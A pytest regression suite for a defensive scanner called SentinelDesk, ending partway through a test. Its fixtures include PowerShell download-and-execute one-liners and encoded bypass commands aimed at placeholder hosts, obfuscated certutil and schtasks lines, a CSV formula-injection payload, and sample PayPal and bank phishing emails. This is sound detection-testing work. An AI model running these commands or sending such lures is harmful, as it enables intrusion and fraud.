"""Comprehensive unit & adversarial regression tests for SentinelDesk."""

from __future__ import annotations

import base64
import csv
from email.message import EmailMessage
import hashlib
import io
import json
import os
from pathlib import Path
import re
import struct
import time
from unittest.mock import patch

import pytest

from sentineldesk import cli
from sentineldesk.file_scanner import scan_file_bytes, scan_file_path
from sentineldesk.fs_safe import (
    MAX_FILE_BYTES,
    SafetyError,
    check_safe_path,
    ensure_distinct_output_dir,
    sanitize_csv_cell,
    sanitize_display,
    sanitize_md_cell,
    write_bytes_atomic,
)
from sentineldesk.gui import _load_report_json
from sentineldesk.hash_check import _parse_json_blocklist, lookup_sha256
from sentineldesk.lab import _build_synthetic_pe32plus_stub, generate_synthetic_lab
from sentineldesk.models import Finding, ScanReport, _json_safe, report_to_dict
from sentineldesk.phish_scanner import scan_email_bytes, scan_email_path
from sentineldesk.reports import (
    _format_size,
    render_csv_report,
    render_html_report,
    render_json_report,
    render_markdown_report,
    write_report_bundle,
)
from sentineldesk.risk_engine import build_report
from sentineldesk.url_scanner import extract_urls_from_text, scan_url


def _make_pe_with_sections(sections: list[tuple[bytes, int, int, int, int, int]], body_size: int = 0x1000) -> bytes:
    """Build a minimal PE32+ byte buffer with custom section table entries.

    Each tuple: (name8, v_size, v_addr, raw_size, raw_ptr, chars).
    """
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    pe_sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x8664, len(sections), 0, 0, 0, 0xF0, 0x0022)
    opt = bytearray(0xF0)
    struct.pack_into("<H", opt, 0, 0x020B)
    sec_table = b"".join(
        struct.pack("<8sIIIIIIHHI", name.ljust(8, b"\x00")[:8], vs, va, rs, rp, 0, 0, 0, 0, ch)
        for name, vs, va, rs, rp, ch in sections
    )
    headers = bytes(dos) + pe_sig + coff + bytes(opt) + sec_table
    if len(headers) < body_size:
        headers = headers.ljust(body_size, b"\x41")
    return headers


def _make_email_bytes(
    *,
    from_hdr: str = "Sender <news@example.org>",
    subject: str = "Monthly Update",
    body_text: str = "Hello world.",
    html_body: str | None = None,
    extra_headers: list[tuple[str, str]] | None = None,
) -> bytes:
    msg = EmailMessage()
    msg["From"] = from_hdr
    msg["To"] = "user@example.org"
    msg["Subject"] = subject
    msg["Date"] = "Mon, 28 Dec 2026 09:00:00 +0000"
    msg["Message-ID"] = "<test-001@example.org>"
    if extra_headers:
        for k, v in extra_headers:
            msg[k] = v
    else:
        msg["Authentication-Results"] = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
    msg.set_content(body_text)
    if html_body is not None:
        msg.add_alternative(html_body, subtype="html")
    return msg.as_bytes()


# ---------------------------------------------------------------------------
# 1. Happy paths: all 6 synthetic lab samples
# ---------------------------------------------------------------------------


def test_synthetic_lab_happy_paths(tmp_path: Path) -> None:
    lab = generate_synthetic_lab(tmp_path / "lab")
    blocklist = lab["blocklist"]

    r_ps1 = scan_file_path(lab["suspicious_ps1"])
    assert r_ps1.verdict == "HIGH_RISK"
    assert r_ps1.risk_score >= 60

    r_pe = scan_file_path(lab["double_ext_pe"], blocklist_path=blocklist)
    assert r_pe.verdict == "HIGH_RISK"
    assert r_pe.risk_score >= 60

    r_eml = scan_email_path(lab["phish_eml"], blocklist_path=blocklist)
    assert r_eml.verdict == "HIGH_RISK"
    assert len(r_eml.metadata["attachments"]) == 1
    assert r_eml.metadata["attachments"][0]["filename"] == "receipt.pdf.exe"
    assert r_eml.metadata["attachments"][0]["verdict"] == "HIGH_RISK"

    phish_url = lab["phish_url"].read_text(encoding="utf-8").strip()
    url_findings, url_meta = scan_url(phish_url, source="url")
    r_url = build_report("url", phish_url, "", 0, url_findings, url_meta, [])
    assert r_url.verdict == "HIGH_RISK"

    r_clean_eml = scan_email_path(lab["clean_eml"])
    assert r_clean_eml.verdict == "SAFE"
    assert r_clean_eml.risk_score == 0

    r_clean_txt = scan_file_path(lab["clean_txt"])
    assert r_clean_txt.verdict == "SAFE"
    assert r_clean_txt.risk_score == 0


# ---------------------------------------------------------------------------
# 2. fs_safe.py fixes (#1 - #4)
# ---------------------------------------------------------------------------


@pytest.mark.skipif(os.name != "nt", reason="Windows extended-length prefix / trailing-space semantics")
def test_ensure_distinct_output_dir_blocks_trailing_space_and_dot(tmp_path: Path) -> None:
    src_dir = tmp_path / "src_folder"
    src_dir.mkdir()
    src_file = src_dir / "sample.txt"
    src_file.write_text("ok", encoding="utf-8")

    # Trailing space / dot on same dir and nonexistent child dir must be refused.
    for variant in (
        Path(str(src_dir) + " "),
        Path(str(src_dir) + "."),
        Path(str(src_dir) + " " + os.sep + "out"),
        Path(str(src_dir) + "." + os.sep + "sub" + os.sep + "out"),
    ):
        with pytest.raises(SafetyError):
            ensure_distinct_output_dir(src_file, variant)

    distinct = tmp_path / "reports_out"
    assert ensure_distinct_output_dir(src_file, distinct) == distinct.resolve(strict=False)


def test_check_safe_path_rejects_drive_relative() -> None:
    for bad in ("C:", "C:relative.txt", "d:foo/bar.txt"):
        with pytest.raises(SafetyError):
            check_safe_path(Path(bad))


def test_write_bytes_atomic_validates_private_mode(tmp_path: Path) -> None:
    dest = tmp_path / "out.bin"
    for bad_mode in (-1, 0o1000, 0o7777):
        with pytest.raises(SafetyError):
            write_bytes_atomic(dest, b"abc", private_mode=bad_mode)
    assert not dest.exists()


def test_sanitize_csv_cell_huge_int_and_edge_prefixes() -> None:
    assert sanitize_csv_cell(10**5000) == "[oversized int]"
    for payload in (
        "=1+1",
        "\ufe0f=1+1",
        "\uff1d1+1",
        "\uff0b1+1",
        "\uff0d1+1",
        "\uff20SUM(A1)",
        '"=1+1',
        '  \ufe0f"=CMD|\' /C calc\'!A0',
    ):
        result = sanitize_csv_cell(payload)
        assert result.startswith("'"), f"Expected leading apostrophe for {payload!r}, got {result!r}"


# ---------------------------------------------------------------------------
# 3. models.py fixes (#5)
# ---------------------------------------------------------------------------


def test_models_json_safe_handles_huge_ints_and_keys() -> None:
    huge = 10**5000
    safe_val = _json_safe({"num": huge, huge: "val", "nested": [huge]})
    assert safe_val["num"] == "[oversized int]"
    assert safe_val["[oversized int]"] == "val"
    assert safe_val["nested"] == ["[oversized int]"]

    report = build_report("file", "x.bin", "0" * 64, huge, [], metadata={"big": huge, huge: 1})
    as_dict = report_to_dict(report)
    assert as_dict["target_size"] == "[oversized int]"
    assert as_dict["metadata"]["big"] == "[oversized int]"
    # Must serialize strictly to JSON without ValueError.
    dumped = json.dumps(as_dict, allow_nan=False)
    assert "[oversized int]" in dumped


# ---------------------------------------------------------------------------
# 4. hash_check.py fixes (#6)
# ---------------------------------------------------------------------------


def test_hash_blocklist_rejects_overflow_float_and_non_bool_synthetic() -> None:
    digest = "a" * 64
    for bad_json in (
        f'{{"hashes": {{"{digest}": "x"}}, "version": 1e999999}}',
        f'{{"hashes": {{"{digest}": "x"}}, "version": -1e999999}}',
        f'{{"hashes": {{"{digest}": "x"}}, "synthetic_demo_only": "true"}}',
        f'{{"hashes": {{"{digest}": "x"}}, "synthetic_demo_only": 1}}',
    ):
        with pytest.raises(SafetyError):
            _parse_json_blocklist(bad_json)

    good = _parse_json_blocklist(
        f'{{"synthetic_demo_only": true, "hashes": {{"{digest}": "ok"}}}}'
    )
    assert digest in good


# ---------------------------------------------------------------------------
# 5. file_scanner.py fixes (#7 - #12)
# ---------------------------------------------------------------------------


def test_pe_overlapping_sections_cached_and_oob_flagged() -> None:
    # 96 overlapping sections pointing to the exact same 256 KiB slice (would be 24 MiB without cache).
    chunk_size = 256 * 1024
    raw_ptr = 0x1000
    sections = [
        (f".s{i}".encode(), chunk_size, 0x1000 * (i + 1), chunk_size, raw_ptr, 0x60000020)
        for i in range(95)
    ]
    # Plus 1 OOB section.
    sections.append((b".oob", 0x1000, 0x90000, 0x5000, 0x1000 + chunk_size, 0x40000040))
    pe = _make_pe_with_sections(sections, body_size=0x1000 + chunk_size)

    t0 = time.perf_counter()
    findings, _meta = scan_file_bytes(pe, "overlap.exe")
    elapsed = time.perf_counter() - t0
    assert elapsed < 3.0, f"Overlapping PE section scan too slow: {elapsed:.2f}s"
    assert any(f.id == "PE-SEC-OOB" for f in findings)


def test_invisible_unicode_double_extension_caught() -> None:
    for ch in ("\u2063", "\u3164", "\u2800", "\u180e", "\u034f"):
        name = f"invoice.pdf.{ch}exe"
        findings, meta = scan_file_bytes(b"hello", name)
        ids = {f.id for f in findings}
        assert "FILE-INVIS" in ids, f"Missing FILE-INVIS for U+{ord(ch):04X}"
        assert "FILE-DBL-EXT" in ids, f"Missing FILE-DBL-EXT for U+{ord(ch):04X}"
        assert meta["double_ext"] is True


def test_pdf_hex_escapes_and_eof_delimiter() -> None:
    pdf_js = b"%PDF-1.7\n1 0 obj << /#4a#53 (alert(1)) >> endobj"
    findings, _ = scan_file_bytes(pdf_js, "evil.pdf")
    assert any(f.id == "PDF-JS" for f in findings)

    pdf_launch_eof = b"%PDF-1.7\n/Launch"
    findings2, _ = scan_file_bytes(pdf_launch_eof, "evil2.pdf")
    assert any(f.id == "PDF-LAUNCH" for f in findings2)

    pdf_benign_path = b"%PDF-1.7\n(See /JS/bundle.js for docs)\n%%EOF"
    findings3, _ = scan_file_bytes(pdf_benign_path, "docs.pdf")
    assert not any(f.id == "PDF-JS" for f in findings3)


def test_script_obfuscation_evasions() -> None:
    # Backtick obfuscation + PowerShell abbreviated flags + en-dash.
    ps_backtick = "I`E`X (New-Object Net.WebClient).DownloadString('http://lab.invalid/a')"
    f1, _ = scan_file_bytes(ps_backtick.encode("utf-8"), "obf.ps1")
    assert any(f.id == "SCR-IEX" for f in f1)
    assert any(f.id == "SCR-DL" for f in f1)

    ps_abbrev_endash = "powershell.exe \u2013w 1 \u2013ex bypass \u2013e SQBuAHQAZQByAG0AZQBkAGkAYQB0AGUARABlAG0AbwA="
    f2, _ = scan_file_bytes(ps_abbrev_endash.encode("utf-8"), "abbrev.ps1")
    ids2 = {f.id for f in f2}
    assert "SCR-ENC" in ids2
    assert "SCR-BYPASS" in ids2

    # Caret obfuscation in .bat + slash prefix + wide gap > 80 chars.
    bat = (
        "c^e^r^t^u^t^i^l " + ("x" * 200) + " /urlcache http://lab.invalid/a\n"
        "schtasks " + ("y" * 200) + " -create /tn demo /tr calc\n"
    )
    f3, _ = scan_file_bytes(bat.encode("utf-8"), "evade.bat")
    ids3 = {f.id for f in f3}
    assert "SCR-CERTUTIL" in ids3
    assert "SCR-SCHTASKS" in ids3


def test_benign_docs_readme_iex_mz_text_zero_fps() -> None:
    readme = (
        "# Security Notes\n"
        "PowerShell Invoke-Expression and certutil -decode are documented here.\n"
        "IEX is also the Investors Exchange stock exchange.\n"
    )
    f_md, _ = scan_file_bytes(readme.encode("utf-8"), "README.md")
    assert f_md == []

    f_txt, _ = scan_file_bytes(b"MZ is the magic header of Windows PE files.\n" * 4, "notes.txt")
    assert f_txt == []

    f_json, _ = scan_file_bytes(
        b'{"note": "certutil -urlcache is a Windows tool; IEX is an acronym"}',
        "doc.json",
    )
    assert f_json == []

    # Bare "IEX" prose inside a non-PowerShell script/file without PS context should not trigger SCR-IEX.
    f_prose, _ = scan_file_bytes(b"Welcome to the IEX stock exchange portal.\n", "info.html")
    assert not any(f.id == "SCR-IEX" for f in f_prose)


def test_extended_decoy_dangerous_exts_and_magic_mismatch() -> None:
    f_dbl, meta = scan_file_bytes(b"data", "notes.7z.pyw")
    assert meta["double_ext"] is True
    assert any(f.id == "FILE-DBL-EXT" for f in f_dbl)

    for pair in ("report.docm.xll", "page.html.diagcab", "doc.rar.one", "sheet.xlsm.appref-ms"):
        fx, _ = scan_file_bytes(b"x", pair)
        assert any(f.id == "FILE-DBL-EXT" for f in fx), f"Expected FILE-DBL-EXT for {pair}"

    # PE disguised as .ps1
    pe = _build_synthetic_pe32plus_stub(b"TEST", ())
    f_ps1_mz, _ = scan_file_bytes(pe, "innocent.ps1")
    assert any(f.id == "FILE-MZ-MISMATCH" for f in f_ps1_mz)

    # Mach-O disguised as .pdf
    f_macho, _ = scan_file_bytes(b"\xcf\xfa\xed\xfe" + b"\x00" * 64, "doc.pdf")
    assert any(f.id == "FILE-MACHO-MISMATCH" for f in f_macho)

    # ISO disguised as .docx
    iso = b"\x00" * 0x8001 + b"CD001" + b"\x00" * 32
    f_iso, _ = scan_file_bytes(iso, "letter.docx")
    assert any(f.id == "FILE-ISO-MISMATCH" for f in f_iso)


# ---------------------------------------------------------------------------
# 6. cli.py fixes (#13)
# ---------------------------------------------------------------------------


def test_cli_rejects_empty_out_and_bad_url_chars(tmp_path: Path) -> None:
    target = tmp_path / "clean.txt"
    target.write_text("hi", encoding="utf-8")

    assert cli.main(["scan-file", str(target), "--out", ""]) == 2
    assert cli.main(["scan-file", str(target), "--out", "   "]) == 2
    assert cli.main(["scan-url", "https://example.org", "--out", ""]) == 2
    assert cli.main(["demo", "--out", ""]) == 2

    for bad_url in (
        "https://example.org/\x85test",
        "https://example.org/\u202etest",
        "https://example.org/\ud800test",
    ):
        with pytest.raises(ValueError):
            cli._validate_url_input(bad_url)


# ---------------------------------------------------------------------------
# 7. url_scanner.py fixes (#14 - #17)
# ---------------------------------------------------------------------------


def test_url_concatenated_brands_idna_dots_and_encoding() -> None:
    for dom in ("evilpaypal.com", "paypalverify.com", "securepaypal.com", "notamazon.com"):
        findings, _ = scan_url(f"https://{dom}/login")
        assert any("brand" in f.title.lower() for f in findings), f"Missed brand spoof on {dom}"

    f_dot, _ = scan_url("https://paypal\u3002com\u3002evil.invalid/login")
    assert any("dot" in f.title.lower() for f in f_dot)

    # Double-encoded dangerous extension
    f_ext, _ = scan_url("https://files.example.org/invoice.pdf%252eexe")
    assert any("double-extension" in f.title.lower() or ".exe" in f.title.lower() for f in f_ext)

    # Arbitrary %XX in netloc
    f_pct, _ = scan_url("https://ex%61mple.org/login")
    assert any("percent-encoding" in f.title.lower() for f in f_pct)

    # Schemeless-authority HTTP/HTTPS URLs
    for bad in ("http:evil.invalid", "https:///evil.invalid"):
        fm, _ = scan_url(bad)
        assert any("malformed" in f.title.lower() for f in fm), f"Missed malformed authority for {bad}"


def test_url_defanged_extractor_and_query_backslash_non_fp() -> None:
    sample = "Check hxxps[://]evil[.]invalid/a and hxxps[//]phish[.]invalid/b"
    urls = extract_urls_from_text(sample)
    assert "hxxps[://]evil[.]invalid/a" in urls
    assert "hxxps[//]phish[.]invalid/b" in urls

    f_defang, meta_d = scan_url("hxxps[://]evil[.]invalid/a")
    assert meta_d["is_defanged"] is True
    assert meta_d["host"] == "evil.invalid"

    # Backslash in query/fragment must NOT trigger authority-backslash FP.
    f_q, _ = scan_url("https://example.org?path=a\\b")
    assert not any("backslash" in f.title.lower() for f in f_q)
    f_frag, _ = scan_url("https://example.org#a\\b")
    assert not any("backslash" in f.title.lower() for f in f_frag)
    # Backslash inside authority MUST still trigger.
    f_auth, _ = scan_url("https://trusted.example.org\\@evil.invalid/login")
    assert any("backslash" in f.title.lower() for f in f_auth)


def test_url_open_redirect_javascript_and_no_typo() -> None:
    f_js, _ = scan_url("https://example.org/go?redirect=javascript%253aalert(1)")
    assert any("open-redirect" in f.title.lower() for f in f_js)

    f_oct, _ = scan_url("http://0177.0.0.1/")
    assert all("obfuscated obfuscated" not in f.title.lower() for f in f_oct)


# ---------------------------------------------------------------------------
# 8. phish_scanner.py fixes (#18 - #23)
# ---------------------------------------------------------------------------


def test_phish_newsletter_normal_font_sizes_zero_fps() -> None:
    html = (
        "<html><body>"
        '<p style="font-size:14px">Hello</p>'
        '<p style="font-size:16px">News</p>'
        '<p style="font-size:12px">Details</p>'
        '<p style="font-size:11pt">Schedule</p>'
        '<p style="font-size:20px">Header</p>'
        '<p style="font-size:100%">Full</p>'
        '<p style="font-size:1em">Normal</p>'
        '<p style="font-size:0.9rem">Footnote</p>'
        "</body></html>"
    )
    eml = _make_email_bytes(html_body=html)
    report = scan_email_bytes(eml, "newsletter.eml")
    assert report.risk_score == 0
    assert report.verdict == "SAFE"


def test_phish_html_evasions_important_svg_nested_anchors() -> None:
    html = (
        "<html><body>"
        '<span style="opacity:0 !important">hidden opacity lure</span>'
        '<div style="height:0px !important">hidden zero height lure</div>'
        '<svg><a xlink:href="http://evil.invalid/svg"><text>https://paypal.com/verify</text></a></svg>'
        '<a href="http://evil.invalid/first">https://paypal.com/login'
        '<a href="https://example.org/safe">click</a></a>'
        '<p><a href="https://example.org/a">Hello</a><a href="https://example.org/b">World</a></p>'
        "</body></html>"
    )
    eml = _make_email_bytes(html_body=html)
    report = scan_email_bytes(eml, "evasions.eml")
    titles = [f.title for f in report.findings]
    assert any("opacity:0" in t for t in titles)
    assert any("zero-height" in t for t in titles)
    assert any("does not match actual destination" in t for t in titles)
    # Verify both SVG and nested phishing URLs were extracted and scanned.
    scanned_urls = [u["url"] for u in report.metadata["urls"]]
    assert any("evil.invalid/svg" in u for u in scanned_urls)
    assert any("evil.invalid/first" in u for u in scanned_urls)


def test_phish_forged_prepended_auth_results() -> None:
    eml = _make_email_bytes(
        extra_headers=[
            ("Authentication-Results", "forged.example; spf=pass; dkim=pass; dmarc=pass"),
            ("Authentication-Results", "mx.real.example; spf=temperror; dkim=none; dmarc=fail"),
        ]
    )
    report = scan_email_bytes(eml, "forged_auth.eml")
    assert report.metadata["auth"]["spf"] == "temperror"
    assert report.metadata["auth"]["dkim"] == "none"
    assert report.metadata["auth"]["dmarc"] == "fail"
    assert any("conflicting email authentication" in f.title.lower() for f in report.findings)
    assert any("disagreed" in w.lower() for w in report.warnings)


def test_phish_nested_eml_attachment_and_duplicate_content_type() -> None:
    inner_eml = _make_email_bytes(
        from_hdr='"PayPal Support" <alert@paypa1-verify.invalid>',
        subject="URGENT: Account will be suspended within 24 hours",
        body_text="Verify your account at http://evil.invalid/login",
        extra_headers=[("Authentication-Results", "mx.test; spf=fail; dkim=fail; dmarc=fail")],
    )
    outer = EmailMessage()
    outer["From"] = "Forwarder <fwd@example.org>"
    outer["To"] = "user@example.org"
    outer["Subject"] = "Fwd: Check this"
    outer["Date"] = "Mon, 28 Dec 2026 09:00:00 +0000"
    outer["Message-ID"] = "<outer-001@example.org>"
    outer["Authentication-Results"] = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
    outer.set_content("Forwarding suspicious email.")
    outer.add_attachment(
        inner_eml,
        maintype="application",
        subtype="octet-stream",
        filename="suspicious.eml",
    )
    report = scan_email_bytes(outer.as_bytes(), "outer.eml")
    assert any("impersonates paypal" in f.title.lower() for f in report.findings)
    assert any("spf authentication failed" in f.title.lower() for f in report.findings)

    # Duplicate Content-Type header detection
    raw_dup_ct = (
        b"From: sender@example.org\r\n"
        b"To: user@example.org\r\n"
        b"Subject: Test\r\n"
        b"Date: Mon, 28 Dec 2026 09:00:00 +0000\r\n"
        b"Content-Type: text/plain\r\n"
        b"Content-Type: text/html\r\n"
        b"Content-Transfer-Encoding: 7bit\r\n"
        b"Content-Transfer-Encoding: base64\r\n"
        b"\r\n"
        b"Hello\r\n"
    )
    dup_report = scan_email_bytes(raw_dup_ct, "dup_ct.eml")
    assert any("Duplicate 'Content-Type' header" in f.title for f in dup_report.findings)
    assert any("Duplicate 'Content-Transfer-Encoding' header" in f.title for f in dup_report.findings)

    # Nested message/rfc822 EmailMessage attachment (multipart in email.policy.default)
    inner_msg = EmailMessage()
    inner_msg["From"] = '"PayPal Support" <alert@paypa1-verify.invalid>'
    inner_msg["Subject"] = "URGENT: Your account will be suspended within 24 hours"
    inner_msg["Authentication-Results"] = "mx.test; spf=fail; dkim=fail; dmarc=fail"
    inner_msg.set_content("Verify at http://evil.invalid/login")
    outer_rfc = EmailMessage()
    outer_rfc["From"] = "Forwarder <fwd@example.org>"
    outer_rfc["To"] = "user@example.org"
    outer_rfc["Subject"] = "Fwd: Nested message"
    outer_rfc["Date"] = "Mon, 28 Dec 2026 09:00:00 +0000"
    outer_rfc["Message-ID"] = "<outer-002@example.org>"
    outer_rfc["Authentication-Results"] = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
    outer_rfc.set_content("See attached email.")
    outer_rfc.add_attachment(inner_msg, filename="fwd.eml")
    rfc_report = scan_email_bytes(outer_rfc.as_bytes(), "outer_rfc.eml")
    assert any("impersonates paypal" in f.title.lower() for f in rfc_report.findings)
    assert any("spf authentication failed" in f.title.lower() for f in rfc_report.findings)
    assert any(a["content_type"] == "message/rfc822" for a in rfc_report.metadata["attachments"])


def test_phish_display_name_zwsp_and_cyrillic_homoglyph() -> None:
    for display in ('"Pay\u200bPal Support"', '"P\u0430yPal Support"'):
        eml = _make_email_bytes(from_hdr=f"{display} <alert@other-domain.invalid>")
        report = scan_email_bytes(eml, "spoof.eml")
        assert any("impersonates paypal" in f.title.lower() for f in report.findings), (
            f"Missed display-name impersonation for {display!r}"
        )


# ---------------------------------------------------------------------------
# 9. risk_engine.py & reports.py fixes (#24 - #27)
# ---------------------------------------------------------------------------


def test_risk_engine_huge_int_and_string_warning() -> None:
    report = build_report(
        "file",
        10**5000,  # type: ignore[arg-type]
        "0" * 64,
        10**5000,
        [],
        warnings="Single warning message",  # type: ignore[arg-type]
    )
    assert report.target_name == "[oversized int]"
    assert report.warnings == ["Single warning message"]


def test_reports_huge_size_and_bundle_rollback(tmp_path: Path) -> None:
    assert "oversized" in _format_size(10**4000)
    report = build_report(
        "file",
        "huge.bin",
        "0" * 64,
        10**4000,
        [],
        metadata={"huge_val": 10**5000},
    )
    html_out = render_html_report(report)
    md_out = render_markdown_report(report)
    json_out = render_json_report(report)
    csv_out = render_csv_report(report)
    assert "oversized" in html_out
    assert r"\[oversized int\]" in md_out
    assert "[oversized int]" in json_out
    assert csv_out  # rendered without error

    # Rollback test: fail on 3rd file write and verify zero partial files remain.
    out_dir = tmp_path / "bundle_rollback"
    call_count = 0
    from sentineldesk import reports as reports_mod

    orig_write = reports_mod.write_text_atomic

    def flaky_write(*args, **kwargs):
        nonlocal call_count
        call_count += 1
        if call_count == 3:
            raise SafetyError("simulated disk failure")
        return orig_write(*args, **kwargs)

    with patch.object(reports_mod, "write_text_atomic", side_effect=flaky_write):
        with pytest.raises(SafetyError, match="simulated disk failure"):
            write_report_bundle(report, out_dir)

    assert not any(out_dir.iterdir())


# ---------------------------------------------------------------------------
# 10. Report CSP exact SHA-256 hash & XSS/CSV/MD escaping
# ---------------------------------------------------------------------------


def test_html_csp_exact_sha256_and_escaping() -> None:
    xss = '<script>alert("xss")</script> & =1+1 | `code` [link](http://evil.invalid)'
    finding = Finding(
        id="XSS-1",
        category="file",
        severity="HIGH",
        score=28,
        title=xss,
        evidence=xss,
        explanation=xss,
        recommendation=xss,
        source=xss,
    )
    report = build_report("file", xss, "a" * 64, 123, [finding], metadata={"note": xss})

    html_doc = render_html_report(report)
    csp_match = re.search(r"style-src 'sha256-([^']+)'", html_doc)
    style_match = re.search(r"<style>(.*?)</style>", html_doc, re.DOTALL)
    assert csp_match and style_match
    expected_hash = base64.b64encode(
        hashlib.sha256(style_match.group(1).encode("utf-8")).digest()
    ).decode("ascii")
    assert csp_match.group(1) == expected_hash
    assert "<script>" not in html_doc
    assert "&lt;script&gt;" in html_doc

    csv_doc = render_csv_report(report)
    rows = list(csv.reader(io.StringIO(csv_doc)))
    assert len(rows) == 2

    md_doc = render_markdown_report(report)
    assert "`" not in md_doc
    assert "<script>" not in md_doc
    assert "&lt;script&gt;" in md_doc


# ---------------------------------------------------------------------------
# 11. gui.py fixes (#28 - #29)
# ---------------------------------------------------------------------------


def test_gui_load_report_json_recursion_and_overflow_bounds(tmp_path: Path) -> None:
    deep_path = tmp_path / "deep.json"
    deep_path.write_text("[" * 5000 + "]" * 5000, encoding="utf-8")
    with pytest.raises(ValueError, match="Invalid or deeply nested JSON report"):
        _load_report_json(deep_path)

    inf_float_path = tmp_path / "inf_float.json"
    inf_float_path.write_text(
        '{"verdict": "SAFE", "risk_score": 0, "target_size": 0, "metadata": {"x": 1e999999}}',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="Non-finite"):
        _load_report_json(inf_float_path)

    huge_size_path = tmp_path / "huge_size.json"
    huge_size_path.write_text(
        f'{{"verdict": "SAFE", "risk_score": 0, "findings": [], "target_size": {10**16}}}',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="target_size"):
        _load_report_json(huge_size_path)


# ---------------------------------------------------------------------------
# 12. v1.1.0 tunnel, tracking-link, lure & SSRF checks
# ---------------------------------------------------------------------------


def test_v11_tunnel_tracking_and_ssrf_guards() -> None:
    from sentineldesk.reputation import _is_public_ip, build_lookup_links, peek_redirect_chain

    # 1. Ephemeral anonymous tunnel + malware word + auto-generated multi-hyphen subdomain
    fs_t, meta_t = scan_url("https://hits-adware-gallery-nations.trycloudflare.com")
    rep_t = build_report("url", "hits-adware-gallery-nations.trycloudflare.com", "", 0, fs_t, metadata=meta_t)
    assert rep_t.verdict == "HIGH_RISK"
    assert rep_t.risk_score >= 70
    assert "virustotal" in meta_t.get("lookup_links", {})

    # 2. Opaque short tracking path + terse single-letter query params
    fs_k, meta_k = scan_url("https://khatabook.com/t/tB9CnPsA9Z0A?s=pr&m=w")
    rep_k = build_report("url", "https://khatabook.com/t/tB9CnPsA9Z0A?s=pr&m=w", "", 0, fs_k, metadata=meta_k)
    assert rep_k.verdict == "SUSPICIOUS"
    assert rep_k.risk_score >= 25

    # 3. Normal legitimate clean URLs remain SAFE (0/100)
    for clean_u in (
        "https://campus-news.invalid/library/spring-hours",
        "https://github.com/python/cpython",
        "https://example.com/docs/getting-started",
    ):
        fs_c, _ = scan_url(clean_u)
        rep_c = build_report("url", clean_u, "", 0, fs_c)
        assert rep_c.verdict == "SAFE"
        assert rep_c.risk_score == 0

    # 4. SSRF blocking on private/loopback/metadata IPs
    for bad_ip in ("127.0.0.1", "10.0.0.5", "169.254.169.254", "192.168.1.1", "::1", "::ffff:127.0.0.1"):
        assert _is_public_ip(bad_ip) is False
    assert _is_public_ip("8.8.8.8") is True
    chain, _, warnings = peek_redirect_chain("http://127.0.0.1:8080/secret")
    assert len(chain) == 1
    assert warnings

    # 5. Read-only lookup link builder
    links = build_lookup_links("https://example.com/test")
    assert links["virustotal"].startswith("https://www.virustotal.com/gui/url/")
    assert links["urlscan"].startswith("https://urlscan.io/search/")


# ---------------------------------------------------------------------------
# 13. v1.2.0 context-aware script scoring, real bank phish signals & benchmark
# ---------------------------------------------------------------------------


def test_v12_context_aware_scoring_and_eval_benchmark() -> None:
    import sys

    bench_dir = Path(__file__).resolve().parents[1] / "benchmarks"
    if str(bench_dir) not in sys.path:
        sys.path.insert(0, str(bench_dir))
    import eval_dataset

    res = eval_dataset.evaluate()
    # Every benign item stays SAFE (FP=0) and risky items are caught!
    assert res["fp"] == 0, f"Unexpected false positives: {res['rows']}"
    assert res["fn"] <= 1, f"Unexpected false negatives: {res['rows']}"
    assert res["precision"] == 1.0

    # Verify comment-spoofed malware with fake diagnostic comments stays HIGH_RISK
    spoof = (
        b"@echo off\r\n"
        b"# Get-CimInstance Get-PhysicalDisk Get-MpComputerStatus Get-NetFirewallProfile\r\n"
        b'powershell -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://evil.invalid/x\')"\r\n'
    )
    fs, meta = scan_file_bytes(spoof, "spoof.bat")
    rep = build_report("file", "spoof.bat", meta["sha256"], len(spoof), fs, metadata=meta)
    assert rep.verdict == "HIGH_RISK"

    # Verify compauth=fail, SCL>=5, BCL>=7, and bare cloud-VPS Return-Path all fire
    bank_eml = (
        b"From: BANCO DO BRADESCO LIVELO <banco.bradesco@other.invalid>\r\n"
        b"Return-Path: root@ubuntu-s-1vcpu-1gb-35gb-intel-sfo3-99\r\n"
        b"Subject: Pontos expirando hoje!\r\n"
        b"Authentication-Results: spf=temperror; dkim=none; dmarc=temperror; compauth=fail reason=001\r\n"
        b"X-MS-Exchange-Organization-SCL: 5\r\n"
        b"X-Microsoft-Antispam: BCL:9;\r\n"
        b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
        b"Resgatar agora: https://blog1seguimentmydomaine2bra.me/\r\n"
    )
    rep_e = scan_email_bytes(bank_eml, "bank.eml")
    assert rep_e.verdict == "HIGH_RISK"
    assert rep_e.risk_score == 100
    titles = " | ".join(f.title for f in rep_e.findings)
    assert "compauth=fail" in titles
    assert "raw cloud VPS" in titles
    assert "SCL=5" in titles
    assert "BCL=9" in titles


# ---------------------------------------------------------------------------
# 14. v1.3.0 phishing-kit brand coverage, PHP/lure rules, non-FPs & ReDoS
# ---------------------------------------------------------------------------


def test_v13_phish_module_brands_php_paths_and_redos() -> None:
    import sys

    from sentineldesk.url_scanner import (
        _BRAND_CONTEXT_RE,
        _PHISH_KIT_PATH_RE,
        _SOCIAL_LURE_PATH_RE,
    )

    # 1. All common-word & official-domain controls stay SAFE (0/100)
    for safe_url in (
        "https://www.facebook.com/login.php",
        "https://store.steampowered.com/",
        "https://www.reddit.com/r/python/",
        "https://open.spotify.com/",
        "https://discord.com/",
        "https://ebay.de/",
        "https://gitlab.com/",
        "https://stream.com/",
        "https://team.com/",
        "https://switch.com/",
        "https://credit.com/",
        "https://original.com/",
        "https://steam-boiler-repairs.example.com/",
        "https://my-origin-story.example.com/",
    ):
        fs, meta = scan_url(safe_url)
        rep = build_report("url", safe_url, "", 0, fs, metadata=meta)
        assert rep.verdict == "SAFE", f"False positive on {safe_url}: {rep.findings}"
        assert rep.risk_score == 0, f"Expected 0 score on {safe_url}, got {rep.risk_score}"

    # 2. Inert .invalid phishing patterns fire accurately with clean titles
    fs_fb, meta_fb = scan_url("https://facebook.com.security-check.invalid/login.php")
    rep_fb = build_report("url", "fb", "", 0, fs_fb, metadata=meta_fb)
